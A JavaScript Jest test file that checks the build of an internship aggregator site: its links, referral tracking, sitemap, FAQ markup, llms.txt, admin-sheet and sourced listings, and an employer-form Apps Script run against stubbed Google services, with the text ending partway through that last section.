'use strict';

/**
 * The aggregator's build (aggregator/build.js), run as Cloudflare Pages runs it,
 * into a temporary folder. It checks what would otherwise break silently: a link
 * to a page that was not written, a sign-up the portal cannot credit to the
 * aggregator, a domain the registration form cannot tick, a draft company made
 * public, or a page that is noindex but still in the sitemap. Then the same with
 * rows from the admin sheet, as docs/aggregator-admin.md describes them, and with
 * outside.json as it is.
 */
const fs = require('fs');
const os = require('os');
const path = require('path');
const vm = require('vm');
const { build, loadSheet, parseCsv, records } = require('./build');
const { SIGNUP_REF } = require('../utils/signupRef');
const { DOMAINS, SELECTABLE_DOMAIN_NAMES } = require('../config/domains');
const { VENTURES } = require('../config/ventures');
const COMPANIES = require('./companies.json');
const OUTSIDE = require('./outside.json');

const SITE = 'https://aggregator.example.test';
const PORTAL = 'https://virtualinternships.entrepreneurshipnetwork.net';
const unescape = (s) => s.replace(/&amp;/g, '&');

function files(dir, base = dir) {
    return fs.readdirSync(dir, { withFileTypes: true }).flatMap((e) => (e.isDirectory()
        ? files(path.join(dir, e.name), base) : [path.relative(base, path.join(dir, e.name))]));
}

const htmlIn = (dir) => Object.fromEntries(files(dir).filter((f) => f.endsWith('.html')).map((f) => [f, fs.readFileSync(path.join(dir, f), 'utf8')]));

/** Links inside the site that lead to no page or file. */
function brokenLinks(dir, built) {
    const missing = [];
    for (const [file, html] of Object.entries(built)) {
        for (const [, url] of html.matchAll(/(?:href|src)="(\/[^"]*)"/g)) {
            const p = unescape(url).split(/[?#]/)[0].replace(/\/$/, '') || '/index';
            if (![p, `${p}.html`].some((f) => fs.existsSync(path.join(dir, f)))) missing.push(`${file} → ${url}`);
        }
    }
    return missing;
}

/** Every link into the portal carries a ref it records, and every Apply ticks a real domain. */
function expectPortalLinksTracked(built) {
    const links = Object.values(built).flatMap((html) => [...html.matchAll(/href="(https:\/\/virtualinternships[^"]*)"/g)].map((m) => new URL(unescape(m[1]))));
    const register = links.filter((u) => u.pathname === '/register.html');
    expect(register.length).toBeGreaterThan(0);
    for (const u of links) {
        expect(u.origin).toBe(PORTAL);
        if (u.pathname === '/register.html' || u.pathname === '/') expect(u.searchParams.has('ref')).toBe(true);
        if (u.searchParams.has('ref')) {
            expect(u.searchParams.get('ref')).toMatch(SIGNUP_REF);
            expect(u.searchParams.get('ref')).toMatch(/^agg(-|$)/);
        }
    }
    for (const u of register) {
        expect(u.searchParams.get('role')).toBe('student');
        if (u.searchParams.has('domain')) expect(SELECTABLE_DOMAIN_NAMES).toContain(u.searchParams.get('domain'));
    }
    // A plain sign-up (the mentor page's) has no domain to tick; an Apply always does.
    const applies = Object.values(built).flatMap((html) => [...html.matchAll(/href="([^"]+)">Apply Through/g)].map((m) => new URL(unescape(m[1]))));
    expect(applies.length).toBeGreaterThan(0);
    for (const u of applies) expect(SELECTABLE_DOMAIN_NAMES).toContain(u.searchParams.get('domain'));
}

let out;
let pages;
beforeAll(() => {
    out = fs.mkdtempSync(path.join(os.tmpdir(), 'aggregator-'));
    build(out, SITE);
    pages = htmlIn(out);
});
afterAll(() => fs.rmSync(out, { recursive: true, force: true }));

test('one internship per domain a new intern can choose, and one per venture, each with its page', () => {
    const listed = Object.keys(pages).filter((f) => f.startsWith(`internships${path.sep}`));
    expect(listed).toHaveLength(DOMAINS.filter((d) => d.selectable).length + VENTURES.length);
    expect(pages['internships.html'].match(/<li class="card"/g)).toHaveLength(listed.length);
});

test('every link inside the site leads to a page or file that was built', () => {
    expect(brokenLinks(out, pages)).toEqual([]);
});

test('every way into the portal carries a ref it will record, and every Apply ticks a real domain', () => {
    expectPortalLinksTracked(pages);
});

test('Career resources explain a paid section, then open it in the portal, which takes payment first', () => {
    const home = pages['index.html'];
    expect(home).toContain('<a href="/resume">Build your resume</a>');
    expect(home).toContain('<a href="/mentors">Find a mentor</a>');
    // The portal's paywalls: /resume-portal is gated by middleware/studioGate.js, and mentor
    // sessions are bought in the dashboard's Coin Marketplace (#ten-extras-mount).
    for (const [file, slug, paid] of [['resume.html', 'resume', `${PORTAL}/resume-portal/?ref=agg-resume&`],
        ['mentors.html', 'mentors', `${PORTAL}/student-dashboard.html?ref=agg-mentors&`]]) {
        const page = unescape(pages[file]);
        expect(page).toMatch(/<h2>What you get<\/h2>[\s\S]*<h2>How it works<\/h2>[\s\S]*<h2>What is paid<\/h2>/);
        expect(page).not.toMatch(/https:\/\/(resume|mentor)\.entrepreneurshipnetwork\.net/);
        // A new student registers first: the portal sends registration nowhere else.
        const signUp = page.indexOf(`href="${PORTAL}/register.html?role=student&ref=agg-${slug}&`);
        expect(signUp).toBeGreaterThan(-1);
        expect(page.indexOf(`href="${paid}`)).toBeGreaterThan(signUp);
    }
    expect(unescape(pages['mentors.html'])).toMatch(/student-dashboard\.html\?[^"#]*#ten-extras-mount"/);
    // The checkout lets the student pick the mentor (or leave it to the coordinator).
    expect(unescape(pages['mentors.html'])).toMatch(/choose your mentor from the list, or leave the choice to your coordinator/);
});

test('an upcoming company stays a draft until it has an internship', () => {
    const page = (c) => `companies${path.sep}${c.name.toLowerCase().replace(/[^a-z0-9]+/g, '-')}.html`;
    const ventures = new Set(VENTURES.map((v) => v.name));
    for (const c of COMPANIES) {
        const shown = c.status !== 'upcoming' || ventures.has(c.name);
        expect([c.name, Boolean(pages[page(c)])]).toEqual([c.name, shown]);
    }
    expect(pages[page({ name: 'TEN Book Engine' })]).toContain('Project Intern');
});

test('the sitemap lists exactly the pages that may be indexed', () => {
    const inSitemap = [...fs.readFileSync(path.join(out, 'sitemap.xml'), 'utf8').matchAll(/<loc>([^<]+)<\/loc>/g)].map((m) => m[1]);
    const indexable = Object.entries(pages).filter(([, html]) => !/<meta name="robots" content="noindex">/.test(html))
        .map(([, html]) => html.match(/<link rel="canonical" href="([^"]+)">/)[1]);
    expect(inSitemap.sort()).toEqual(indexable.sort());
    expect(inSitemap).toContain(`${SITE}/`);
    expect(inSitemap.every((u) => u.startsWith(SITE))).toBe(true);
});

const text = (s) => s.replace(/&#39;/g, '\'').replace(/&quot;/g, '"').replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&amp;/g, '&');
/** The home page's structured data. [^<]* also checks that nothing in it can close its script tag. */
const graphOf = (html) => JSON.parse(html.match(/<script type="application\/ld\+json">([^<]*)<\/script>/)[1])['@graph'];

test('the home page answers students\' questions with what the site says, and marks them up for search engines', () => {
    const graph = graphOf(pages['index.html']);
    // One organisation across TEN's sites, with one list of profiles: the portal home page's.
    const portal = fs.readFileSync(path.join(__dirname, '..', 'public', 'index.html'), 'utf8');
    const ten = JSON.parse(portal.match(/<script type="application\/ld\+json">([\s\S]*?)<\/script>/)[1])['@graph'].find((n) => n['@type'] === 'Organization');
    expect(graph.find((n) => n['@type'] === 'Organization')).toEqual(ten);
    expect(ten.sameAs).toContain('https://www.linkedin.com/company/the-entrepreneurship-network');
    expect(graph.find((n) => n['@type'] === 'WebSite')).toMatchObject({ name: 'TEN Internships', url: `${SITE}/`, publisher: { '@id': ten['@id'] } });
    // Google reads FAQ markup only when the page shows the same questions and answers.
    const faq = graph.find((n) => n['@type'] === 'FAQPage').mainEntity.map((q) => [q.name, q.acceptedAnswer.text]);
    const shown = pages['index.html'].match(/<section class="sec alt" id="faq">([\s\S]*?)<\/section>/)[1];
    expect([...shown.matchAll(/<h3>([^<]*)<\/h3>\s*<p>([^<]*)<\/p>/g)].map((m) => [text(m[1]), text(m[2])])).toEqual(faq);
    // The lengths and fees are the registration form's.
    const answer = Object.fromEntries(faq);
    expect(answer['How long is a TEN internship?']).toBe('You choose the length when you register: 1 week, 15 days, 1 month, 45 days, 3 months or 6 months.');
    expect(answer['Does a TEN internship cost anything?']).toBe('It is free if you choose 45 days, 3 months or 6 months. The other lengths cost ₹2000 for 1 week, ₹1500 for 15 days and ₹1000 for 1 month.');
    expect(Object.values(pages).filter((html) => html.includes('application/ld+json'))).toHaveLength(1);
});

test('llms.txt gives AI assistants the same answers and links every page the sitemap lists, and no other', () => {
    const llms = fs.readFileSync(path.join(out, 'llms.txt'), 'utf8');
    expect(llms).toMatch(/^# TEN Internships\n\n> Internships from TEN, The Entrepreneurship Network: \d+ internships at \d+ TEN companies\./);
    for (const q of graphOf(pages['index.html']).find((n) => n['@type'] === 'FAQPage').mainEntity) {
        expect(llms).toContain(`\n- **${q.name}** ${q.acceptedAnswer.text}\n`);
    }
    const inSitemap = [...fs.readFileSync(path.join(out, 'sitemap.xml'), 'utf8').matchAll(/<loc>([^<]+)<\/loc>/g)].map((m) => m[1]);
    const linked = [...llms.matchAll(/\]\(([^)]+)\)/g)].map((m) => m[1]).filter((u) => u.startsWith(SITE));
    expect(linked.sort()).toEqual(inSitemap.sort());
    // Headings only where llmstxt.org puts them: the title, then the lists of links.
    expect(llms.match(/^#+ .*/gm)).toEqual(['# TEN Internships', '## Internships', '## Companies', '## Pages', '## Optional']);
});

test('without SITE_URL, as on a preview, nothing can be indexed', () => {
    const preview = fs.mkdtempSync(path.join(os.tmpdir(), 'aggregator-preview-'));
    try {
        build(preview, '');
        const html = files(preview).filter((f) => f.endsWith('.html')).map((f) => fs.readFileSync(path.join(preview, f), 'utf8'));
        expect(html.every((h) => h.includes('<meta name="robots" content="noindex">'))).toBe(true);
        expect(fs.readFileSync(path.join(preview, 'robots.txt'), 'utf8')).toContain('Disallow: /');
    } finally {
        fs.rmSync(preview, { recursive: true, force: true });
    }
});

test('a CSV field can hold commas, quotes and line breaks, as Google Sheets writes them', () => {
    expect(parseCsv('a,"b, c","say ""hi""\nthere"\r\n1,,3\n')).toEqual([['a', 'b, c', 'say "hi"\nthere'], ['1', '', '3']]);
    expect(parseCsv('x')).toEqual([['x']]);
});

test('a tab without the sheet\'s columns fails the build, so a sign-in page never empties the site', () => {
    expect(() => records('<!DOCTYPE html><html>Sign in</html>', 'Internships')).toThrow(/no status, company, title, domain and description columns$/);
    expect(records('Name,LinkedIn\n\n Acme ,\n', 'Companies')).toEqual([{ name: 'Acme', linkedin: '', rowNumber: 3 }]);
});

describe('with the admin sheet', () => {
    const internships = `Status,Company,Title,Domain,Industry,Description,Responsibilities,Skills,Location,Duration,Stipend,Eligibility,Openings,Deadline,Featured
Published,TEN Marketing,Influencer Campaign Intern,Business Development,Marketing,"Plan influencer campaigns for TEN Marketing's clients.
Report what each campaign brought in.","Shortlist creators for a brief
Draft the outreach, with ""a clear ask""","Outreach, Research, Spreadsheets",Hybrid (Pune),3 months,"₹5,000 a month",Final-year students,4,2026-12-31,TRUE
Draft,TEN Marketing,Draft Intern,Business Development,,Not ready yet.,,,,,,,,,
Published,TEN Marketing,Closed Intern,Business Development,,It closed yesterday.,,,,,,,,2026-12-15,
Published,TEN Marketing,Last Day Intern,Business Development,,Today is its last day.,,,,,,,,2026-12-16,
Published,Nobody Co,Ghost Intern,HR,,No such company.,,,,,,,,,
Published,TEN Marketing,Painter Intern,Painting,,No such domain.,,,,,,,,,
Published,TEN Marketing,Indian Date Intern,HR,,A date the build cannot read.,,,,,,,,31/12/2026,
Published,TEN,Python Development Intern,Python Development,,The address of the portal's own.,,,,,,,,,
Published,Acme Labs,Research Intern On A Long Project With A Very Long Title,data science,,A company the sheet adds.,,,,,,,,,
Published,TEN Healthcare,Health Data Intern,Data Science,,Clean and chart health data.,,,,,,,,,
`;
    const companies = `Name,Status,Industry,Description,Website,LinkedIn
Acme Labs,Active,Research,A research lab the sheet adds.,https://acme.example.com,
TEN Marketing,,,,,https://www.linkedin.com/company/ten-marketing-example
TEN Investing,Hidden,,,,
TEN Art,,,,,http://not-https.example.com
`;
    const page = (slug) => sheetPages[`internships${path.sep}${slug}.html`];
    let sheetOut;
    let sheetPages;
    let result;
    beforeAll(() => {
        sheetOut = fs.mkdtempSync(path.join(os.tmpdir(), 'aggregator-sheet-'));
        const sheet = { internships: records(internships, 'Internships'), companies: records(companies, 'Companies') };
        result = build(sheetOut, SITE, { sheet, now: Date.parse('2026-12-16T12:00:00+05:30') });
        sheetPages = htmlIn(sheetOut);
    });
    afterAll(() => fs.rmSync(sheetOut, { recursive: true, force: true }));

    test('a Published row becomes an internship page with what its row says', () => {
        const html = page('influencer-campaign-intern-ten-marketing');
        for (const said of ['Hybrid (Pune)', '₹5,000 a month', '31 December 2026', '<dt>Openings</dt><dd>4</dd>', 'Final-year students',
            'Report what each campaign brought in.', 'Shortlist creators for a brief', '&quot;a clear ask&quot;', '<li>Spreadsheets</li>', 'badge-feat']) {
            expect(html).toContain(said);
        }
        expect(html).toContain('register.html?role=student&amp;domain=Business%20Development');
    });

    test('a featured internship comes first, on the home page and in the list', () => {
        for (const f of ['index.html', 'internships.html']) {
            expect(sheetPages[f].match(/<li class="card"[\s\S]*?<\/li>/)[0]).toContain('Influencer Campaign Intern');
        }
    });

    test('a draft, or a row past its deadline, is not on the site; the last day still is', () => {
        expect(page('draft-intern-ten-marketing')).toBeUndefined();
        expect(page('closed-intern-ten-marketing')).toBeUndefined();
        expect(page('last-day-intern-ten-marketing')).toContain('16 December 2026');
    });

    test('a row the site cannot show is left out, and the build says which row and why', () => {
        expect(result.problems).toEqual(expect.arrayContaining([
            'Internships row 6 is not on the site: no company is called "Nobody Co"',
            'Internships row 7 is not on the site: "Painting" is not a domain on the registration form',
            'Internships row 8 is not on the site: its deadline "31/12/2026" is not a date written like 2026-12-31',
            'Internships row 9 is not on the site: another internship already has its address, /internships/python-development-intern-ten',
            'Companies row 5: its linkedin "http://not-https.example.com" does not start with https://, so it is left out'
        ]));
        expect(result.problems).toHaveLength(5);
        expect(page('python-development-intern-ten')).not.toContain('The address of the portal');
    });

    test('the Companies tab adds a company, edits one, and hides one with its internships', () => {
        expect(sheetPages[`companies${path.sep}acme-labs.html`]).toContain('Research Intern On A Long Project');
        expect(sheetPages[`companies${path.sep}ten-marketing.html`]).toContain('https://www.linkedin.com/company/ten-marketing-example');
        expect(sheetPages[`companies${path.sep}ten-investing.html`]).toBeUndefined();
        expect(page('project-intern-ten-investing')).toBeUndefined();
        expect(sheetPages[`companies${path.sep}ten-art.html`]).not.toContain('not-https');
        // An upcoming company shows once it has an internship.
        expect(sheetPages[`companies${path.sep}ten-healthcare.html`]).toContain('Health Data Intern');
    });

    test('every link still works, and every Apply still carries a ref the portal records', () => {
        expect(brokenLinks(sheetOut, sheetPages)).toEqual([]);
        expectPortalLinksTracked(sheetPages);
    });
});

/** Rows with an Apply link: internships the sourcing agent (docs/sourcing-agent.md) found on companies' own websites. */
describe('an internship found on another company\'s website', () => {
    const internships = `Status,Company,Title,Domain,Description,Responsibilities,Skills,Industry,Location,Duration,Stipend,Eligibility,Openings,Deadline,Featured,Apply link,Checked
Published,Orbit Analytics,Data Science Intern,Data Science,"Orbit Analytics builds forecasting tools for retailers.
The intern cleans sales data and tests forecasting models.","Clean and join sales data
Test forecasting models","Python, SQL",,Bengaluru,6 months,"₹20,000 a month",,,2026-12-31,FALSE,https://jobs.example.com/orbit/data-science-intern,2026-12-15
Published,Orbit Analytics,Quiet Intern,Data Science,Only what its posting says.,,,,Remote,,,,,,FALSE,https://jobs.example.com/orbit/quiet,2026-12-02
Published,Orbit Analytics,Plain Link Intern,Data Science,Its link is not https.,,,,Remote,,,,,,FALSE,http://jobs.example.com/orbit/plain,2026-12-15
Published,Orbit Analytics,Nowhere Intern,Data Science,It has no location.,,,,,,,,,,FALSE,https://jobs.example.com/orbit/nowhere,2026-12-15
Published,Orbit Analytics,Unchecked Intern,Data Science,Nobody checked it.,,,,Remote,,,,,,FALSE,https://jobs.example.com/orbit/unchecked,
Published,Orbit Analytics,Stale Intern,Data Science,Last checked a month ago.,,,,Remote,,,,,,FALSE,https://jobs.example.com/orbit/stale,2026-11-16
Pending review,Orbit Analytics,Waiting Intern,Data Science,Not approved yet.,,,,Remote,,,,,,FALSE,https://jobs.example.com/orbit/waiting,2026-12-15
`;
    const companies = `Name,Status,Industry,Description,Website,LinkedIn
Orbit Analytics,Upcoming,Analytics,Orbit Analytics builds forecasting tools for retailers.,https://orbit.example.com,
`;
    let dir;
    let built;
    let result;
    beforeAll(() => {
        dir = fs.mkdtempSync(path.join(os.tmpdir(), 'aggregator-found-'));
        result = build(dir, SITE, {
            sheet: { internships: records(internships, 'Internships'), companies: records(companies, 'Companies') },
            now: Date.parse('2026-12-16T12:00:00+05:30')
        });
        built = htmlIn(dir);
    });
    afterAll(() => fs.rmSync(dir, { recursive: true, force: true }));
    const page = (slug) => built[`internships${path.sep}${slug}.html`];
    /** The page's own part, above the band that offers a TEN internship and the cards of others. */
    const own = (slug) => page(slug).split('<section class="band">')[0];

    test('its Apply opens the company\'s posting, and its page says only what its row says', () => {
        const html = own('data-science-intern-orbit-analytics');
        expect(html).toContain('<a class="btn btn-go btn-block" href="https://jobs.example.com/orbit/data-science-intern" rel="nofollow">Apply on Orbit Analytics\'s website</a>');
        expect(html).toContain('TEN found this internship on Orbit Analytics\'s own website. You apply there, and Orbit Analytics chooses its interns.');
        for (const said of ['Bengaluru', '<dt>Duration</dt><dd>6 months</dd>', '₹20,000 a month', '<dt>Checked open</dt><dd>15 December 2026</dd>',
            '31 December 2026', 'Clean and join sales data', '<li>SQL</li>', 'Apply on company site']) {
            expect(html).toContain(said);
        }
        // Nothing of a TEN internship: its badge, fees, lengths, certificate, steps or Apply.
        for (const ten of ['TEN programme', '<dt>Fee</dt>', 'Lengths and fees', '<dt>Certificate</dt>', 'Mark your attendance', 'Apply Through']) {
            expect(html).not.toContain(ten);
        }
    });

    test('beside it, the page offers a TEN internship in its domain, credited to it', () => {
        const band = unescape(page('data-science-intern-orbit-analytics').match(/<section class="band">[\s\S]*?<\/section>/)[0]);
        expect(band).toContain(`href="${PORTAL}/register.html?role=student&domain=Data%20Science&ref=agg-data-science-intern-orbit-analytics&`);
        expect(band).toContain('>Start a TEN internship in Data Science</a>');
        expect(band).toContain(`${PORTAL}/internships/data-science?ref=agg-data-science-intern-orbit-analytics"`);
    });

    test('what its row leaves blank is "Not listed", never a TEN default', () => {
        const html = own('quiet-intern-orbit-analytics');
        for (const blank of ['Duration', 'Stipend', 'Eligibility']) expect(html).toContain(`<dt>${blank}</dt><dd>Not listed</dd>`);
        for (const ten of ['Unpaid', 'What you will do', 'Skills you will use', 'badge-quiet']) expect(html).not.toContain(ten);
    });

    test('one with a bad link, no location, or no recent check is left out, and the build says why', () => {
        expect(result.problems).toEqual([
            'Internships row 4 is not on the site: its apply link "http://jobs.example.com/orbit/plain" does not start with https://',
            'Internships row 5 is not on the site: an internship with an apply link needs its location',
            'Internships row 6 is not on the site: an internship with an apply link needs the day it was last checked open, written like 2026-12-31',
            'Internships row 7 is not on the site: it was last checked open on 16 November 2026, more than 14 days ago'
        ]);
        for (const slug of ['plain-link-intern', 'nowhere-intern', 'unchecked-intern', 'stale-intern', 'waiting-intern']) {
            expect(page(`${slug}-orbit-analytics`)).toBeUndefined();
        }
    });

    test('it takes turns with TEN\'s own, so the first cards of a page show both', () => {
        const companies = [...built['internships.html'].matchAll(/<li class="card"[^>]*data-company="([^"]*)"/g)].map((m) => m[1]);
        expect(companies.slice(0, 5)).toEqual(['Orbit Analytics', 'TEN', 'Orbit Analytics', 'TEN', 'TEN']);
    });

    test('the site stops saying every internship is TEN\'s, or applied for through TEN', () => {
        const card = built['internships.html'].match(/<li class="card"[^>]*data-company="Orbit Analytics"[\s\S]*?<p class="card-foot">.*/)[0];
        expect(card).toContain('<span class="badge">Apply on company site</span>');
        expect(built['internships.html']).toContain('<title>Internships at TEN and other companies | TEN Internships</title>');
        expect(built['index.html']).toContain('Internships from TEN, The Entrepreneurship Network, and other companies. Each one says where you apply for it.');
        expect(built['index.html']).not.toMatch(/<meta name="description" content="[^"]*remote internships/);
        const faq = Object.fromEntries(graphOf(built['index.html']).find((n) => n['@type'] === 'FAQPage').mainEntity.map((q) => [q.name, q.acceptedAnswer.text]));
        expect(faq['How do I apply for an internship here?']).toMatch(/another company's website is applied for on that website, with the company\.$/);
        expect(fs.readFileSync(path.join(dir, 'llms.txt'), 'utf8')).toMatch(/^# TEN Internships\n\n> Internships from TEN, The Entrepreneurship Network, and other companies: \d+ internships at \d+ companies\./);
    });

    test('every link still works, and every way into the portal is still tracked', () => {
        expect(brokenLinks(dir, built)).toEqual([]);
        expectPortalLinksTracked(built);
    });
});

/** The file itself. The sourcing agent changes it every week, so these are the checks on its pull request. */
describe('outside.json', () => {
    const published = OUTSIDE.internships.filter((r) => r.status === 'Published');
    // The day of the newest check, so these tests do not fail once the file is 14 days old.
    const now = Date.parse(`${published.map((r) => r.checked).sort().pop()}T12:00:00+05:30`);
    let dir;
    let built;
    let result;
    beforeAll(async () => {
        dir = fs.mkdtempSync(path.join(os.tmpdir(), 'aggregator-outside-'));
        result = build(dir, SITE, { sheet: await loadSheet({}), now });
        built = htmlIn(dir);
    });
    afterAll(() => fs.rmSync(dir, { recursive: true, force: true }));

    test('every Published entry is on the site, and the build finds nothing wrong with it', () => {
        expect(result.problems).toEqual([]);
        const applies = Object.values(built).flatMap((html) => [...html.matchAll(/href="([^"]+)" rel="nofollow">Apply on /g)].map((m) => text(m[1])));
        expect(applies.sort()).toEqual(published.map((r) => r['apply link']).sort());
        expect(brokenLinks(dir, built)).toEqual([]);
        expectPortalLinksTracked(built);
    });

    test('an entry is Published or Rejected, says where to check it, and names a company; a company no entry names is gone', () => {
        for (const r of OUTSIDE.internships) {
            expect(r).toMatchObject({ status: expect.stringMatching(/^(Published|Rejected)$/), check: expect.stringMatching(/^https:\/\//) });
        }
        expect(OUTSIDE.companies.map((c) => c.name).sort()).toEqual([...new Set(OUTSIDE.internships.map((r) => r.company))].sort());
    });

    test('it holds nobody\'s email or phone number: the file and the site are public', () => {
        const words = [...OUTSIDE.internships, ...OUTSIDE.companies].flatMap((r) => Object.values(r)).filter((v) => !v.includes('https://')).join('\n');
        expect(words).not.toMatch(/\S@\S|\b[6-9]\d{4}[ -]?\d{5}\b/);
    });

    test('the admin sheet, once connected, adds its rows after the file\'s', async () => {
        const row = 'Status,Company,Title,Domain,Description\nPublished,TEN,Campus Ambassador,HR,Tell your college about TEN.\n';
        const fetched = jest.spyOn(global, 'fetch').mockResolvedValue({ ok: true, text: async () => row });
        try {
            const sheet = await loadSheet({ SHEET_INTERNSHIPS_CSV: 'https://sheet.example.test/internships.csv' });
            expect(sheet.internships.map((r) => r.title)).toEqual([...OUTSIDE.internships.map((r) => r.title), 'Campus Ambassador']);
            expect(sheet.companies).toHaveLength(OUTSIDE.companies.length);
        } finally {
            fetched.mockRestore();
        }
    });
});

/** A Trending cell: the day the sourcing agent saw students talking about an internship, and the report that shows it. */
describe('an internship students are talking about', () => {
    const internships = `Status,Company,Title,Domain,Description,Location,Featured,Apply link,Checked,Trending
Published,Orbit Analytics,Plain Intern,Data Science,Nothing in the news.,Remote,FALSE,https://jobs.example.com/orbit/plain,2026-12-15,
Published,Orbit Analytics,Hot Intern,Data Science,Applications opened this week.,Remote,FALSE,https://jobs.example.com/orbit/hot,2026-12-15,2026-12-14 https://news.example.com/orbit-opens-internships
Published,Orbit Analytics,Old News Intern,Data Science,In the news a month ago.,Remote,FALSE,https://jobs.example.com/orbit/old,2026-12-15,2026-11-20 https://news.example.com/orbit-last-month
Published,Orbit Analytics,Hearsay Intern,Data Science,Someone wrote only yes.,Remote,FALSE,https://jobs.example.com/orbit/hearsay,2026-12-15,yes
Published,Orbit Analytics,Tomorrow Intern,Data Science,It names a day still to come.,Remote,FALSE,https://jobs.example.com/orbit/tomorrow,2026-12-15,2026-12-17 https://news.example.com/orbit-tomorrow
Published,Orbit Analytics,Picked Intern,Data Science,Featured by the admin.,Remote,TRUE,https://jobs.example.com/orbit/picked,2026-12-15,
`;
    const companies = `Name,Status,Industry,Description,Website,LinkedIn
Orbit Analytics,Upcoming,Analytics,Orbit Analytics builds forecasting tools for retailers.,https://orbit.example.com,
`;
    let dir;
    let built;
    let result;
    beforeAll(() => {
        dir = fs.mkdtempSync(path.join(os.tmpdir(), 'aggregator-trending-'));
        result = build(dir, SITE, {
            sheet: { internships: records(internships, 'Internships'), companies: records(companies, 'Companies') },
            now: Date.parse('2026-12-16T12:00:00+05:30')
        });
        built = htmlIn(dir);
    });
    afterAll(() => fs.rmSync(dir, { recursive: true, force: true }));
    /** The page's own part, above the band and the cards of other internships. */
    const own = (slug) => built[`internships${path.sep}${slug}-orbit-analytics.html`].split('<section class="band">')[0];
    const titles = (html) => [...html.matchAll(/<li class="card"[\s\S]*?<h3><a href="[^"]*">([^<]*)<\/a>/g)].map((m) => m[1]);
    const cardOf = (html, title) => html.split('<li class="card"').find((c) => c.includes(`>${title}</a>`));

    test('it comes right after the featured ones, with a Trending badge', () => {
        for (const f of ['index.html', 'internships.html']) expect(titles(built[f]).slice(0, 3)).toEqual(['Picked Intern', 'Hot Intern', 'Plain Intern']);
        expect(cardOf(built['internships.html'], 'Hot Intern')).toContain('<span class="badge badge-trend">Trending</span>');
        expect(cardOf(built['internships.html'], 'Plain Intern')).toContain('<span class="badge">Apply on company site</span>');
    });

    test('its page links to the report, and the badge goes 14 days after that day', () => {
        expect(own('hot-intern')).toContain('<span class="badge badge-trend">Trending</span>');
        expect(own('hot-intern')).toContain('<dt>Trending</dt><dd><a href="https://news.example.com/orbit-opens-internships" rel="nofollow">Reported on 14 December 2026</a></dd>');
        expect(own('old-news-intern')).not.toContain('Trending');
        expect(cardOf(built['internships.html'], 'Old News Intern')).toContain('<span class="badge">Apply on company site</span>');
    });

    test('a Trending the site cannot read shows no badge, keeps the internship up, and the build says which row', () => {
        expect(result.problems).toEqual([
            'Internships row 5: its trending "yes" is not the day it was seen trending and a link, written like 2026-12-31 https://..., so it shows no Trending badge',
            'Internships row 6: its trending "2026-12-17 https://news.example.com/orbit-tomorrow" is not the day it was seen trending and a link, written like 2026-12-31 https://..., so it shows no Trending badge'
        ]);
        for (const slug of ['hearsay-intern', 'tomorrow-intern']) {
            expect(own(slug)).toContain('Apply on Orbit Analytics\'s website');
            expect(own(slug)).not.toContain('Trending');
        }
    });

    test('every link still works, and every way into the portal is still tracked', () => {
        expect(brokenLinks(dir, built)).toEqual([]);
        expectPortalLinksTracked(built);
    });
});

/**
 * The employer form: the Apps Script in docs/aggregator-admin.md, as an admin pastes it, run against
 * a stand-in for Google's services. It cannot prove Google's API behaves as written, only that the
 * script asks for what the build needs and files an answer where the build reads it.
 */
describe('the employer form', () => {
    const script = fs.readFileSync(path.join(__dirname, '..', 'docs', 'aggregator-admin.md'), 'utf8').match(/```js\n([\s\S]*?)```/)[1];
    const FORM_URL = 'https://docs.google.com/forms/d/e/form-1/viewform';
    const HEADERS = ['Status', 'Company', 'Title', 'Domain', 'Description', 'Responsibilities', 'Skills', 'Industry', 'Location',
        'Duration', 'Stipend', 'Eligibility', 'Openings', 'Deadline', 'Featured', 'Apply link', 'Checked', 'Trending']; // the order the admin sheet has
    const col = (h) => HEADERS.indexOf(h);
    const isDate = (v) => Object.prototype.toString.call(v) === '[object Date]';

    // A tab is its rows, as getValues() gives them. Sheets keeps a leading ' out of the value.
    function tab(rows) {
        const t = { rows, sent: [], notes: {} };
        t.getDataRange = () => ({ getValues: () => rows.map((r) => rows[0].map((_, j) => (r[j] === undefined ? '' : r[j]))) });
        t.getMaxRows = () => 1000;
        t.insertRowsAfter = () => {};
        t.getRange = (row, column) => ({
            setValues: ([values]) => { t.sent.push([...values]); rows[row - 1] = values.map((v) => (typeof v === 'string' ? v.replace(/^'/, '') : v)); },
            setNote: (note) => { t.notes[`${row},${column}`] = note; }
        });
        return t;
    }

    function fakeForm() {
        const f = { items: [], destination: null };
        const item = () => {
            const it = { required: false };
            f.items.push(it);
            const api = {
                setTitle: (t) => { it.title = t; return api; },
                setHelpText: () => api,
                setRequired: (r) => { it.required = r; return api; },
                setChoiceValues: (c) => { it.choices = [...c]; return api; },
                setValidation: () => api
            };
            return api;
        };
        return Object.assign(f, {
            setDescription: () => f, setConfirmationMessage: () => f,
            addTextItem: item, addParagraphTextItem: item, addListItem: item, addDateItem: item,
            setDestination: (type, id) => { f.destination = id; return f; },
            getDestinationId: () => f.destination, getId: () => 'form-1', getPublishedUrl: () => FORM_URL
        });
    }

    const internships = tab([HEADERS,
        ['Published', 'TEN Marketing', 'Influencer Campaign Intern', 'Business Development', 'Plan influencer campaigns.', '', '', '', '', '', '', '', '', '', true],
        // The unticked boxes the sheet shows below its last row
        ...[1, 2, 3].map(() => HEADERS.map((h) => (h === 'Featured' ? false : '')))]);
    const companies = tab([['Name', 'Status', 'Industry', 'Description', 'Website', 'LinkedIn'], ...COMPANIES.map((c) => [c.name, '', '', '', '', ''])]);
    const form = fakeForm();
    const triggers = [];
    const props = {};
    const logs = [];
    const sheet = { getId: () => 'sheet-1', getSheetByName: (name) => ({ Internships: internships, Companies: companies })[name] };
    const validation = () => { const b = { requireTextIsEmail: () => b, requireTextMatchesPattern: () => b, requireWholeNumber: () => b, setHelpText: () => b, build: () => ({}) }; return b; };
    const appsScript = vm.createContext({
        SpreadsheetApp: { getActive: () => sheet, openById: (id) => (id === 'sheet-1' ? sheet : null), flush() {} },
        FormApp: { create: () => form, openById: () => form, createTextValidation: validation, DestinationType: { SPREADSHEET: 'SPREADSHEET' } },
        ScriptApp: { newTrigger: (fn) => ({ forForm: (f) => ({ onFormSubmit: () => ({ create: () => triggers.push({ fn, form: f }) }) }) }) },
        PropertiesService: { getScriptProperties: () => ({ getProperty: (k) => props[k] || null, setProperty: (k, v) => { props[k] = v; } }) },
        LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) },
        Logger: { log: (m) => logs.push(m) }
    });
    vm.runInContext(script, appsScript);

    /** Sends answers, keyed by question, as Forms does: a question left blank is not in the response. */
    const submit = (answers) => {
